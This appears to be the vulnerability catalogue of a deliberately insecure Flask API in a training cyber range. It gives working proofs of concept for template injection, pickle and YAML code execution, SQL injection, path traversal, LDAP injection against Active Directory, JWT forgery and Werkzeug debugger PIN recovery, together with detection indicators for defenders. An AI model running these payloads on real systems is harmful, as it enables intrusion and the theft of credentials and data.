# Internal Services API: deliberate vulnerabilities

This service is part of the Battleworld cyber range. It is a fictional company's back-office API and it is
vulnerable on purpose so that offensive frameworks and detection tooling have something realistic to work
against. Run it only inside the isolated range network. Never expose port 8000 to a real network.

Every entry below was written to be genuinely exploitable on the range host `app01` (Ubuntu 20.04, Python 3.8,
Flask 1.1.1, Werkzeug 0.16.1, Jinja2 2.10.1, PyYAML 5.3.1, PyJWT 1.7.1, ldap3 2.4.1, psycopg2 2.8.4).
`tests/smoke.sh` exercises each proof of concept against those exact package versions.

Conventions used in the proofs of concept:

```bash
API=http://10.10.20.20:8000        # app01; the local test stack uses http://127.0.0.1:18083
```

No request below carries credentials unless the entry says so. Customer id `1001` is the first seeded
customer in every generated instance; `GET $API/api/customers?per_page=1` returns a valid id if it differs.

| ID  | Title                                                        | Endpoint                                   | Outcome                              |
|-----|--------------------------------------------------------------|--------------------------------------------|--------------------------------------|
| A01 | No authentication on data endpoints                          | all of `/api/*`                            | anonymous read and write             |
| A02 | Server-side template injection                               | `POST /api/billing/statement`              | remote code execution as `svcapi`    |
| A03 | Insecure deserialisation (pickle)                            | `POST /api/reports/run`, Redis report cache | remote code execution as `svcapi`    |
| A04 | Unsafe YAML load                                             | `POST /api/import/customers`               | remote code execution as `svcapi`    |
| A05 | SQL injection                                                | `GET /api/customers?q=`                    | full database read and write         |
| A06 | Path traversal                                               | `GET /api/files?path=`                     | arbitrary file read, directory listing |
| A07 | LDAP injection, directory bind password disclosed            | `GET /api/staff/lookup?name=`              | Active Directory enumeration, domain credential |
| A08 | Secrets exposure and forgeable admin tokens                  | `GET /api/debug/env`, `GET /api/admin/config` | every service secret              |
| A09 | Flask debug mode, Werkzeug interactive debugger              | any unhandled exception, `/console`        | source disclosure, code execution    |
| A10 | Excessive data exposure                                      | `GET /api/customers`, `GET /api/customers/<id>` | card numbers, tax IDs, password hashes |

Where the service logs: `/var/lib/internal-api/logs/api.log`, one JSON object per request (including requests
answered by the debugger). Query strings and the first 4096 bytes of request bodies are recorded, so every
payload below is visible to the detection side.

---

## A01 No authentication on data endpoints

- **Location:** `app.py`, `_check_api_key()` and the `REQUIRE_KEY` flag near the top of the file.
- **Description:** The `X-API-Key` check is implemented but only runs when the environment variable
  `REQUIRE_KEY=1` is set. The systemd unit does not set it, so every endpoint answers anonymous callers.
  A wrong key is ignored as well.
- **Proof of concept:**

  ```bash
  curl -s "$API/api/customers?per_page=3"
  curl -s "$API/api/customers/1001" -H 'X-API-Key: not-the-key'
  ```

  Both return full records with HTTP 200.
- **Impact:** Anyone who can reach port 8000 can read and modify all customer and billing data and reach
  every other weakness in this document without credentials.
- **MITRE ATT&CK:** T1190 Exploit Public-Facing Application (T1210 Exploitation of Remote Services when
  reached after a pivot), T1213 Data from Information Repositories.
- **Seen in the log as:** requests to `/api/*` from addresses other than the portal host.

## A02 Server-side template injection in the statement renderer

- **Location:** `app.py`, `billing_statement()`: the `template` field of the JSON body is passed to
  `render_template_string()`.
- **Description:** The caller supplies the Jinja2 template. Expressions are evaluated in the application's
  template environment, which gives access to `config`, `request` and, through Python object attributes, to
  the `os` module.
- **Proof of concept:**

  ```bash
  # evaluation
  curl -s -X POST "$API/api/billing/statement" -H 'Content-Type: application/json' \
    -d '{"customer_id": 1001, "template": "{{ 7*7 }}"}'
  # -> 49

  # secrets held in the Flask config (database, LDAP bind account, API key, JWT secret)
  curl -s -X POST "$API/api/billing/statement" -H 'Content-Type: application/json' \
    -d '{"customer_id": 1001, "template": "{{ config.items() }}"}'

  # command execution
  cat > /tmp/ssti.json <<'EOF'
  {"customer_id": 1001, "template": "{{ config.__class__.__init__.__globals__['os'].popen('id; hostname').read() }}"}
  EOF
  curl -s -X POST "$API/api/billing/statement" -H 'Content-Type: application/json' --data-binary @/tmp/ssti.json
  # -> uid=...(svcapi) gid=...(svcapi) ...
  ```

  A second gadget that does not depend on Flask:
  `{{ lipsum.__globals__['__builtins__']['__import__']('os').popen('id').read() }}`.
  Note that the widely copied `{{ lipsum.__globals__['os'] }}` and `{{ cycler.__init__.__globals__.os }}`
  payloads fail on Jinja2 2.10.1 (that module does not import `os` until 2.11); they raise an
  `UndefinedError`, which lands in the debugger (A09).
- **Impact:** Remote code execution as the service account `svcapi` on `app01`, which also hosts PostgreSQL
  and Redis.
- **MITRE ATT&CK:** T1190 / T1210, T1059.006 Command and Scripting Interpreter: Python, T1059.004 Unix Shell.
- **Seen in the log as:** `POST /api/billing/statement` with `{{`, `__globals__`, `__class__` or `popen` in
  `body`; a child process of `python3 /opt/internal-api/app.py` on the host.

## A03 Insecure deserialisation in the report runner

- **Location:** `app.py`, `reports_run()`: `pickle.loads(base64.b64decode(params))` on the request field, and
  `pickle.loads()` on the cached result read back from Redis.
- **Description:** The portal sends report parameters as a base64-encoded Python pickle. The service
  unpickles whatever it receives. Report results are also stored in Redis as pickles under the key
  `bwapi:report:<report>:<md5 of the JSON-encoded parameters>` for 900 seconds; for a run without parameters
  the suffix is the MD5 of `{}`, `99914b932bd37a50b983c5e7c90ae93b`.
- **Proof of concept (request body):**

  ```bash
  PAYLOAD=$(python3 - <<'EOF'
  import base64, pickle, subprocess
  class Run(object):
      def __reduce__(self):
          return (subprocess.check_output, (["sh", "-c", "id; hostname"],))
  print(base64.b64encode(pickle.dumps(Run(), 2)).decode())
  EOF
  )
  curl -s -X POST "$API/api/reports/run" -H 'Content-Type: application/json' \
    -d "{\"report\": \"top_balances\", \"params\": \"$PAYLOAD\"}"
  # -> {"error": "params must decode to a dictionary", "got": "b'uid=...(svcapi) ...'"}
  ```

- **Proof of concept (cache poisoning, needs write access to Redis on app01, which has no password):**

  ```bash
  python3 - <<'EOF' | redis-cli -h 10.10.20.20 -x SET "bwapi:report:top_balances:99914b932bd37a50b983c5e7c90ae93b"
  import pickle, sys
  class Poison(object):
      def __reduce__(self):
          return (eval, ("{'report': 'top_balances', 'rows': [], 'whoami': __import__('os').popen('id').read()}",))
  sys.stdout.buffer.write(pickle.dumps(Poison(), 2))
  EOF
  curl -s -X POST "$API/api/reports/run" -H 'Content-Type: application/json' -d '{"report": "top_balances"}'
  # -> {"report": "top_balances", "rows": [], "whoami": "uid=...(svcapi) ...", "cache": "hit"}
  ```

  The second vector only applies remotely if Redis listens on a reachable address; on localhost-only Redis it
  is a local privilege path from any account on `app01` to `svcapi`.
- **Impact:** Remote code execution as `svcapi`. The cache vector also lets an attacker with Redis access
  tamper with report results or take over the next caller's request.
- **MITRE ATT&CK:** T1190 / T1210, T1059.006 Python, T1565.001 Stored Data Manipulation (cache vector).
- **Seen in the log as:** `POST /api/reports/run` whose decoded `params` names a module (`subprocess`,
  `posix`, `os`, `builtins`) instead of being a plain pickled dict (protocol 2 dicts start with `gAJ9`); a
  `400` with `params must decode to a dictionary`; a child process of the service.

## A04 Unsafe YAML load in the customer import

- **Location:** `app.py`, `import_customers()`: `yaml.load(text, Loader=yaml.Loader)`.
- **Description:** `yaml.Loader` is PyYAML's unrestricted loader. Tags such as `!!python/object/apply`
  construct arbitrary Python objects and call arbitrary callables while the document is parsed.
- **Proof of concept:**

  ```bash
  curl -s -X POST "$API/api/import/customers" -H 'Content-Type: text/yaml' \
    --data-binary '!!python/object/apply:subprocess.check_output [["sh", "-c", "id; hostname"]]'
  # -> {"error": "expected a list of ... records", "got": "b'uid=...(svcapi) ...'"}

  # blind variant
  curl -s -X POST "$API/api/import/customers?dry_run=1" -H 'Content-Type: text/yaml' \
    --data-binary '!!python/object/apply:os.system ["touch /tmp/a04"]'
  ```

- **Impact:** Remote code execution as `svcapi`. The endpoint also lets an anonymous caller insert customer
  records (A01).
- **MITRE ATT&CK:** T1190 / T1210, T1059.006 Python.
- **Seen in the log as:** `POST /api/import/customers` with `!!python/` in `body`.

## A05 SQL injection in the customer search

- **Location:** `app.py`, `customers_list()`: the `q` parameter is formatted into the `WHERE` clause with `%`.
- **Description:** The query is built as
  `... WHERE display_name ILIKE '%<q>%' OR email ILIKE '%<q>%' OR customer_no ILIKE '%<q>%' ORDER BY id LIMIT n OFFSET m`
  on one line and executed as-is. The connection is in autocommit mode and the driver accepts several
  statements per call, so UNION, error-based, time-based and stacked techniques all work. Database errors are
  returned to the caller in the JSON `detail` field. The result set has ten columns: integer, eight text
  columns, timestamp.
- **Proof of concept:**

  ```bash
  # portal accounts: username, role, unsalted MD5 password hash, email, API key, reset token
  curl -s -G "$API/api/customers" --data-urlencode \
    "q=zzz' UNION SELECT id, username, role, password_md5, email, api_key, reset_token, NULL, NULL, NULL FROM users--"

  # portal settings table: SMTP password, LDAP bind password, internal API key
  curl -s -G "$API/api/customers" --data-urlencode \
    "q=zzz' UNION SELECT 0, key, value, NULL, NULL, NULL, NULL, NULL, NULL, NULL FROM settings--"

  # error based
  curl -s -G "$API/api/customers" --data-urlencode "q=' AND 1=CAST((SELECT version()) AS int)--"

  # time based, stacked
  curl -s -G "$API/api/customers" --data-urlencode "q='; SELECT pg_sleep(5)--"

  # stacked write (committed immediately)
  curl -s -G "$API/api/customers" --data-urlencode \
    "q='; UPDATE settings SET value = '1' WHERE key = 'maintenance_mode'--"
  ```

  `sqlmap -u "$API/api/customers?q=a" -p q --dbms=postgresql --batch --dump -T users` automates the same
  thing (not part of the smoke test).
- **Impact:** Read and write access to the whole portal database with the privileges of the application
  role: customer PII, card numbers, password hashes, stored secrets, and the ability to change or delete data.
  If the role is a PostgreSQL superuser, `COPY ... TO PROGRAM` extends this to command execution as `postgres`.
- **MITRE ATT&CK:** T1190 / T1210, T1213 Data from Information Repositories, T1552 Unsecured Credentials,
  T1565.001 Stored Data Manipulation.
- **Seen in the log as:** `GET /api/customers` with `UNION`, `SELECT`, `--`, `pg_sleep` or a quote in
  `query` (URL-encoded); `500` responses carrying `database error`; long `duration_ms` for the time-based form.

## A06 Path traversal in the report download

- **Location:** `app.py`, `files()`: `os.path.join(REPORTS_DIR, path)` with no normalisation or containment
  check.
- **Description:** `../` sequences and absolute paths both escape the reports directory. Directories are
  listed as JSON. Files are read in full, so `/proc` and `/sys` entries work too.
- **Proof of concept:**

  ```bash
  curl -s "$API/api/files?path=../../../../etc/passwd"
  curl -s "$API/api/files?path=/etc/battleworld/internal-api.json"     # every service secret
  curl -s "$API/api/files?path=/proc/self/environ" | tr '\0' '\n'
  curl -s "$API/api/files?path=/opt/internal-api/app.py"               # source code
  curl -s "$API/api/files?path=/home"                                  # directory listing
  ```

- **Impact:** Read access to any file readable by `svcapi`: configuration with database and domain
  credentials, source code, SSH keys and shell history of that account, and the inputs needed to compute the
  debugger PIN (A09).
- **MITRE ATT&CK:** T1083 File and Directory Discovery, T1005 Data from Local System, T1552.001 Credentials
  In Files.
- **Seen in the log as:** `GET /api/files` with `..`, `%2F`, or a leading `/` in the `path` parameter.

## A07 LDAP injection in the staff lookup, bind password disclosed

- **Location:** `app.py`, `staff_lookup()` builds the search filter by string concatenation;
  `directory_search()` runs it with the configured bind account.
- **Description:** The filter is
  `(&(objectClass=user)(objectCategory=person)(|(cn=T)(sAMAccountName=T)(mail=T)))` where `T` is the `name`
  parameter, wrapped in `*...*` unless it already contains `*`. Nothing is escaped, so `)` and `(` in the
  parameter add clauses to the filter. The response returns `cn`, `mail`, `title`, `department` and
  `description`, and echoes the filter that was sent. The bind account `svc_portal` and its password are part
  of the service configuration and are returned by `/api/debug/env` and `/api/admin/config` (A08) and by the
  file read in A06.
- **Proof of concept:**

  ```bash
  # every user object in the domain, including service accounts and their descriptions
  curl -s "$API/api/staff/lookup?name=*"

  # accounts with a service principal name (Kerberoasting targets)
  curl -s -G "$API/api/staff/lookup" --data-urlencode 'name=zz*)(servicePrincipalName=*'

  # privileged accounts
  curl -s -G "$API/api/staff/lookup" --data-urlencode 'name=zz*)(adminCount=1'

  # accounts that do not require Kerberos pre-authentication (AS-REP roasting targets)
  curl -s -G "$API/api/staff/lookup" --data-urlencode \
    'name=zz*)(userAccountControl:1.2.840.113556.1.4.803:=4194304'

  # members of Domain Admins
  curl -s -G "$API/api/staff/lookup" --data-urlencode \
    'name=zz*)(memberOf=CN=Domain Admins,CN=Users,DC=corp,DC=battleworld,DC=lan'

  # blind read of an attribute the endpoint does not return: one result means the guess is right
  curl -s -G "$API/api/staff/lookup" --data-urlencode 'name=zz*)(&(sAMAccountName=svc_backup)(description=B*)'

  # the bind credential itself
  curl -s "$API/api/debug/env" | grep -A 5 '"ldap"'
  ```

- **Impact:** Anonymous enumeration of Active Directory through the service's bind account: users, service
  accounts, privileged groups, roasting targets, and attribute values character by character. The disclosed
  bind password is a valid domain credential for direct LDAP, SMB and Kerberos access.
- **MITRE ATT&CK:** T1087.002 Account Discovery: Domain Account, T1069.002 Permission Groups Discovery:
  Domain Groups, T1552.001 Credentials In Files, T1078.002 Valid Accounts: Domain Accounts.
- **Seen in the log as:** `GET /api/staff/lookup` with `)(`, `*)` or attribute names such as
  `servicePrincipalName`, `adminCount`, `memberOf` in `query`; on the domain controller, LDAP searches from
  `app01` with unusual filters (event 1644 when LDAP query logging is on).
- **Verification note:** the local test stack has no domain controller. The smoke test checks the graceful
  failure path, checks that the injected text reaches the filter unescaped, and runs the real handler against
  ldap3's in-memory directory (`tests/ldap_mock_check.py`). The payloads above parse with ldap3 2.4.1; the
  two that use Active Directory specific matching (`userAccountControl` bitwise rule, `memberOf`) have not
  been run against a real domain controller.

## A08 Secrets exposure and forgeable admin tokens

- **Location:** `app.py`, `debug_env()`, `admin_config()`, `token_claims()`, `issue_token()`.
- **Description:**
  1. `GET /api/debug/env` returns the process environment and the loaded configuration to anyone.
  2. `GET /api/admin/config` returns the same configuration to holders of a token with `role: admin`.
     `token_claims()` reads the algorithm from the token header: `alg: none` is accepted without a signature,
     and any HMAC algorithm is verified with the shared secret `battleworld`.
  3. `POST /api/tokens` hands a signed token to any caller, which is enough material to recover the secret
     offline.
- **Proof of concept:**

  ```bash
  # 1. everything, no token
  curl -s "$API/api/debug/env"

  # 2a. unsigned admin token
  b64() { openssl base64 -A | tr '+/' '-_' | tr -d '='; }
  P=$(printf '{"sub":"attacker","role":"admin"}' | b64)
  H=$(printf '{"alg":"none","typ":"JWT"}' | b64)
  curl -s "$API/api/admin/config" -H "Authorization: Bearer $H.$P."

  # 2b. admin token signed with the weak secret
  H=$(printf '{"alg":"HS256","typ":"JWT"}' | b64)
  S=$(printf '%s' "$H.$P" | openssl dgst -sha256 -hmac battleworld -binary | b64)
  curl -s "$API/api/admin/config" -H "Authorization: Bearer $H.$P.$S"

  # 3. a token to crack (hashcat -m 16500, or jwt_tool -C -d wordlist)
  curl -s -X POST "$API/api/tokens" -H 'Content-Type: application/json' -d '{"service": "portal"}'
  ```

- **Impact:** Disclosure of the PostgreSQL credentials, the Active Directory bind account and password, the
  internal API key and the JWT signing secret. These unlock the database directly, give a domain foothold
  (A07) and allow any role to be forged.
- **MITRE ATT&CK:** T1552.001 Credentials In Files, T1082 System Information Discovery, T1606 Forge Web
  Credentials, T1078 Valid Accounts.
- **Seen in the log as:** any `GET /api/debug/env`; `GET /api/admin/config` with status 200 from a host that
  never called `/api/tokens` with the API key (the `Authorization` header itself is not logged).

## A09 Flask debug mode and the Werkzeug interactive debugger

- **Location:** `app.py`, `main()` (`app.debug = True`, `Debugger(app, evalex=True)`) and the `Debugger`
  class; triggers in `customer_detail()` (`int(cid)`), `customers_list()` (`int(page)`),
  `billing_statement()` (`int(None)`), and any template error in A02.
- **Description:** The service runs on the Werkzeug development server with the interactive debugger
  enabled. Any unhandled exception returns the debugger page with a full traceback, source excerpts and
  local paths. The Python console at `/console` and in each traceback frame is protected only by the
  standard Werkzeug PIN, which is left exactly as the library generates it. Werkzeug derives the PIN from the
  service user name, the Flask module path, the network card's MAC address and `/etc/machine-id`, all of
  which can be read through A06.

  The Ubuntu security update of Werkzeug (0.16.1+dfsg1-2ubuntu0.2) added a check that only serves the
  console to requests whose `Host` header is `localhost` or `127.0.0.1`. The `Debugger` subclass turns that
  check off so the console opens under the server's address. The check relies on a header the client
  controls, so without the subclass the same requests succeed with `-H 'Host: 127.0.0.1'`.
- **Proof of concept:**

  ```bash
  # 1. trigger the debugger
  curl -s "$API/api/customers/abc" | grep -o 'EVALEX = [a-z]*\|SECRET = "[^"]*"\|<title>[^<]*'
  curl -s "$API/console" | grep -o 'EVALEX_TRUSTED = [a-z]*'

  # 2. recover the PIN through the file read, unlock the console, run a command
  python3 tests/pin_poc.py "$API" "__import__('os').popen('id; hostname').read()"
  ```

  What the script does, step by step:

  ```bash
  curl -s "$API/api/files?path=/proc/self/status" | grep Uid      # uid of the service, map it in /etc/passwd -> svcapi
  curl -s "$API/api/files?path=/proc/net/route"                   # interface with the default route (ens4 on GCP)
  curl -s "$API/api/files?path=/sys/class/net/ens4/address"       # MAC address, used as a decimal integer
  curl -s "$API/api/files?path=/etc/machine-id"                   # machine id
  # PIN = first nine digits of int(md5(user + "flask.app" + "Flask" + "/usr/lib/python3/dist-packages/flask/app.py"
  #       + str(mac_as_int) + machine_id + "cookiesalt" + "pinsalt")), written as NNN-NNN-NNN
  S=$(curl -s "$API/console" | sed -n 's/.*SECRET = "\([^"]*\)".*/\1/p')
  curl -s -c /tmp/wz.txt "$API/console?__debugger__=yes&cmd=pinauth&pin=<PIN>&s=$S"          # {"auth": true, ...}
  curl -s -b /tmp/wz.txt -G "$API/console" --data-urlencode "__debugger__=yes" --data-urlencode "frm=0" \
    --data-urlencode "s=$S" --data-urlencode "cmd=__import__('os').popen('id').read()"
  ```

  More than ten wrong PIN attempts lock the console until the service restarts.
- **Impact:** Disclosure of source code, file paths and local variables on every error, and interactive
  Python execution as `svcapi` once the PIN is computed.
- **MITRE ATT&CK:** T1190 / T1210, T1059.006 Python, T1082 System Information Discovery.
- **Seen in the log as:** status `500` responses; requests with `__debugger__=yes` in `query`
  (`cmd=pinauth` is a PIN attempt, any other `cmd` with `frm=` is code execution); `GET /console`.

## A10 Excessive data exposure in customer endpoints

- **Location:** `app.py`, `customers_list()`, `customer_detail()`, `fetch_customer()` (`SELECT *`),
  `invoice_detail()`.
- **Description:** The list endpoint returns the tax ID of every customer. The detail endpoint returns the
  whole row plus every card on file with the full card number and expiry, the linked portal account row
  including its unsalted MD5 password hash, API key and reset token, and all records. `per_page` goes up to
  200, so the full customer base is a handful of requests. All data is synthetic.
- **Proof of concept:**

  ```bash
  curl -s "$API/api/customers/1001" | grep -E '"(tax_id|dob|card_number|exp|billing_zip)"'
  curl -s "$API/api/customers?per_page=200" | grep -c '"tax_id"'
  # any customer that has a portal login (1337 in the sample build)
  curl -s "$API/api/customers/1337" | grep -E '"(username|password_md5|api_key)"'
  ```

- **Impact:** Bulk theft of regulated data: government identifiers, dates of birth, payment card numbers,
  industry-specific records, and credentials for the customer portal.
- **MITRE ATT&CK:** T1213 Data from Information Repositories, T1119 Automated Collection, T1552 Unsecured
  Credentials.
- **Seen in the log as:** sequential `GET /api/customers/<id>` requests or `per_page=200` paging from one
  client; large `bytes_out`.

---

## Chains worth demonstrating

1. **Read to shell:** A06 reads `/etc/machine-id` and the MAC address, A09 turns them into the debugger PIN
   and a Python console.
2. **API to domain:** A08 (or A06, or `{{ config }}` in A02) discloses the `svc_portal` bind password; A07
   maps privileged and roastable accounts; the credential is then used directly against the domain
   controller.
3. **Portal to host:** the portal's SQL data (A05) includes `internal_api_url` and `internal_api_key` in the
   `settings` table, which points an attacker on the web tier at this service; A02, A03 or A04 then give code
   execution on `app01`, next to the database.
4. **Cache to code:** unauthenticated Redis on `app01` plus the predictable report key (A03) turns a cache
   write into code execution inside the API process.
